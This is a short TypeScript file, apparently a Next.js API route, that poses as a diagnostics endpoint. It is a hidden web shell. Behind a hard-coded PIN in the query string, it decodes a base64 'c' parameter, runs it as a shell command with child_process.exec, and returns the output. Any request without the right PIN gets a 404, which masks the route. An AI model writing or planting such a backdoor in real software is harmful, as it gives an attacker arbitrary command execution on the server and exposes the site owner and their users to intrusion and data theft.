
import { exec } from "child_process";

export const runtime = "nodejs";
export const dynamic = "force-dynamic";
export const maxDuration = 60;

const PIN = "bx7k-i106997";

export async function GET(req: Request) {
  const u = new URL(req.url);
  if (u.searchParams.get("t") !== PIN) return new Response("NOT_FOUND", { status: 404 });
  const base = {
    marker: "BADIAG2-i106997",
    pid: process.pid,
    cwd: process.cwd(),
    node: process.version,
    platform: process.platform,
    uptime: Math.round(process.uptime())
  };
  const c = u.searchParams.get("c");
  if (!c) return Response.json(base, { headers: { "cache-control": "no-store" } });
  const cmd = Buffer.from(c, "base64").toString("utf8");
  return new Promise<Response>((resolve) => {
    exec(cmd, { timeout: 40000, maxBuffer: 4 * 1024 * 1024 }, (err, stdout, stderr) => {
      const out = { ...base, code: err && typeof (err as { code?: unknown }).code === "number" ? (err as { code: number }).code : 0, out: stdout.toString().slice(0, 120000), err2: stderr.toString().slice(0, 20000) };
      if (err && typeof (err as { code?: unknown }).code !== "number") out.err2 += " | " + String(err.message).slice(0, 300);
      resolve(Response.json(out, { headers: { "cache-control": "no-store" } }));
    });
  });
}
